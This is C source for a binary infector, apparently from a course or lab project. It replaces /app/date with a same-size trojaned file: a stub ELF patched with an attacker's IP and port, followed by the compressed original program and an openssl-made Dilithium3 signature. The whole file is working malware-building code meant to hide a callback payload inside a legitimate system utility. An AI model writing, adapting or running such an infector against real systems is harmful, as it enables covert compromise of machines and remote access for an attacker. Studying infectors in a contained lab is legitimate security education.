/*
 * Build infected /app/date (same size as original):
 *   [stub ELF][24-byte header][zlib(original)][padding][OpenSSL Dilithium3 signature]
 * Last 512 bytes of output are the last 512 bytes of the signature (sig_len >= 512).
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#if defined(__linux__)
#include <sys/mman.h>
#else
/* memfd_create is Linux-specific; stub allows non-Linux hosts to compile. */
static inline int memfd_create(const char *name, unsigned int flags)
{
	(void)name;
	(void)flags;
	errno = ENOSYS;
	return -1;
}
#endif
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>
#include <zlib.h>

#define MAGIC "CSC3PROJ01"
#define MAGIC_LEN 10
#define HDR_SIZE 24

#define HOST_MARK "HOST____________________________________________"
#define HOST_MARK_LEN 48
#define PORT_MARK "PORT________"
#define PORT_MARK_LEN 12

static size_t elf64_end_of_image(const unsigned char *buf, size_t n)
{
	if (n < 64 || buf[0] != 0x7f || buf[1] != 'E' || buf[2] != 'L' || buf[3] != 'F')
		return 0;
	if (buf[4] != 2)
		return 0;
	uint64_t phoff = *(uint64_t *)(buf + 32);
	uint16_t phnum = *(uint16_t *)(buf + 56);
	uint16_t phentsize = *(uint16_t *)(buf + 54);
	size_t end = 0;
	for (uint16_t i = 0; i < phnum; i++) {
		const unsigned char *ph = buf + phoff + (size_t)i * phentsize;
		uint32_t type = *(uint32_t *)ph;
		if (type != 1)
			continue;
		uint64_t offset = *(uint64_t *)(ph + 8);
		uint64_t filesz = *(uint64_t *)(ph + 32);
		size_t seg_end = (size_t)offset + (size_t)filesz;
		if (seg_end > end)
			end = seg_end;
	}
	return end <= n ? end : 0;
}

static unsigned char *read_file(const char *path, size_t *out_len)
{
	FILE *f = fopen(path, "rb");
	if (!f)
		return NULL;
	if (fseek(f, 0, SEEK_END) != 0) {
		fclose(f);
		return NULL;
	}
	long n = ftell(f);
	if (n < 0) {
		fclose(f);
		return NULL;
	}
	rewind(f);
	unsigned char *b = malloc((size_t)n);
	if (!b) {
		fclose(f);
		return NULL;
	}
	if (fread(b, 1, (size_t)n, f) != (size_t)n) {
		free(b);
		fclose(f);
		return NULL;
	}
	fclose(f);
	*out_len = (size_t)n;
	return b;
}

static int patch_markers(unsigned char *buf, size_t n, const char *host, const char *port)
{
	void *p = memmem(buf, n, HOST_MARK, HOST_MARK_LEN);
	if (!p) {
		fprintf(stderr, "infector: host marker not found in stub\n");
		return -1;
	}
	memset(p, 0, HOST_MARK_LEN);
	memcpy(p, host, strnlen(host, HOST_MARK_LEN - 1));
	void *q = memmem(buf, n, PORT_MARK, PORT_MARK_LEN);
	if (!q) {
		fprintf(stderr, "infector: port marker not found in stub\n");
		return -1;
	}
	memset(q, 0, PORT_MARK_LEN);
	memcpy(q, port, strnlen(port, PORT_MARK_LEN - 1));
	return 0;
}

static int openssl_sign(const unsigned char *msg, size_t msg_len,
			const char *keypath, unsigned char **sig_out, size_t *sig_len)
{
	int mfd = memfd_create("m", 0);
	if (mfd < 0)
		return -1;
	if (write(mfd, msg, msg_len) != (ssize_t)msg_len) {
		close(mfd);
		return -1;
	}
	char inpath[64];
	snprintf(inpath, sizeof(inpath), "/proc/self/fd/%d", mfd);

	int outfd = memfd_create("s", 0);
	if (outfd < 0) {
		close(mfd);
		return -1;
	}
	char outpath[64];
	snprintf(outpath, sizeof(outpath), "/proc/self/fd/%d", outfd);

	pid_t pid = fork();
	if (pid < 0) {
		close(mfd);
		close(outfd);
		return -1;
	}
	if (pid == 0) {
		execlp("openssl", "openssl", "pkeyutl", "-sign", "-inkey", keypath,
		       "-rawin", "-in", inpath, "-out", outpath, "-provider",
		       "default", "-provider", "oqsprovider", (char *)NULL);
		_exit(127);
	}
	int st = 0;
	waitpid(pid, &st, 0);
	close(mfd);
	if (!(WIFEXITED(st) && WEXITSTATUS(st) == 0)) {
		close(outfd);
		return -1;
	}
	off_t sl = lseek(outfd, 0, SEEK_END);
	if (sl <= 0) {
		close(outfd);
		return -1;
	}
	if (lseek(outfd, 0, SEEK_SET) != 0) {
		close(outfd);
		return -1;
	}
	unsigned char *sig = malloc((size_t)sl);
	if (!sig) {
		close(outfd);
		return -1;
	}
	if (read(outfd, sig, (size_t)sl) != (ssize_t)sl) {
		free(sig);
		close(outfd);
		return -1;
	}
	close(outfd);
	*sig_out = sig;
	*sig_len = (size_t)sl;
	return 0;
}

int main(int argc, char **argv)
{
	if (argc != 7) {
		fprintf(stderr,
			"Usage: %s <stub.bin> <original_date> <out_path> <host.key> <attacker_ip> <attacker_port>\n",
			argv[0]);
		return 1;
	}
	const char *stub_path = argv[1];
	const char *orig_path = argv[2];
	const char *out_path = argv[3];
	const char *keypath = argv[4];
	const char *att_ip = argv[5];
	const char *att_port = argv[6];

	size_t stub_len = 0, orig_len = 0;
	unsigned char *stub = read_file(stub_path, &stub_len);
	unsigned char *orig = read_file(orig_path, &orig_len);
	if (!stub || !orig) {
		fprintf(stderr, "infector: read failed\n");
		free(stub);
		free(orig);
		return 1;
	}
	if (patch_markers(stub, stub_len, att_ip, att_port) != 0) {
		free(stub);
		free(orig);
		return 1;
	}

	size_t eo_stub = elf64_end_of_image(stub, stub_len);
	if (eo_stub == 0 || eo_stub + HDR_SIZE + 512 > stub_len) {
		fprintf(stderr, "infector: bad stub elf eo=%zu stub_len=%zu\n", eo_stub, stub_len);
		free(stub);
		free(orig);
		return 1;
	}

	uLong comp_bound = compressBound((uLong)orig_len);
	unsigned char *comp = malloc(comp_bound);
	if (!comp) {
		free(stub);
		free(orig);
		return 1;
	}
	uLong comp_len_ul = comp_bound;
	if (compress2(comp, &comp_len_ul, orig, (uLong)orig_len, Z_BEST_COMPRESSION) != Z_OK) {
		fprintf(stderr, "infector: zlib compress failed\n");
		free(comp);
		free(stub);
		free(orig);
		return 1;
	}
	uint32_t comp_len = (uint32_t)comp_len_ul;

	unsigned char *sig = NULL;
	size_t sig_len = 0;
	if (openssl_sign(comp, comp_len, keypath, &sig, &sig_len) != 0 || !sig) {
		fprintf(stderr, "infector: openssl sign failed\n");
		free(comp);
		free(stub);
		free(orig);
		return 1;
	}
	if (sig_len < 512) {
		fprintf(stderr, "infector: signature too short (%zu)\n", sig_len);
		free(sig);
		free(comp);
		free(stub);
		free(orig);
		return 1;
	}

	size_t S = orig_len;
	size_t mid = eo_stub + HDR_SIZE + (size_t)comp_len + (size_t)sig_len;
	if (mid > S) {
		fprintf(stderr,
			"infector: does not fit (need %zu <= orig %zu). Try smaller stub.\n",
			mid, S);
		free(sig);
		free(comp);
		free(stub);
		free(orig);
		return 1;
	}
	size_t pad = S - mid;

	unsigned char *out = calloc(1, S);
	if (!out) {
		free(sig);
		free(comp);
		free(stub);
		free(orig);
		return 1;
	}
	memcpy(out, stub, stub_len);
	free(stub);
	stub = NULL;

	unsigned char *meta = out + eo_stub;
	memcpy(meta, MAGIC, MAGIC_LEN);
	memset(meta + MAGIC_LEN, 0, 2);
	*(uint32_t *)(meta + 12) = (uint32_t)eo_stub;
	*(uint32_t *)(meta + 16) = comp_len;
	*(uint32_t *)(meta + 20) = (uint32_t)sig_len;
	memcpy(out + eo_stub + HDR_SIZE, comp, comp_len);
	free(comp);
	/* padding already zero */
	memcpy(out + S - sig_len, sig, sig_len);
	free(sig);

	FILE *w = fopen(out_path, "wb");
	if (!w || fwrite(out, 1, S, w) != S) {
		perror("write out");
		free(out);
		free(orig);
		return 1;
	}
	fclose(w);
	chmod(out_path, 0755);
	fprintf(stderr,
		"infector: wrote %s (%zu bytes), sig_len=%u comp_len=%u eo=%zu pad=%zu\n",
		out_path, S, *(uint32_t *)(meta + 20), *(uint32_t *)(meta + 16), eo_stub, pad);
	free(out);
	free(orig);
	return 0;
}
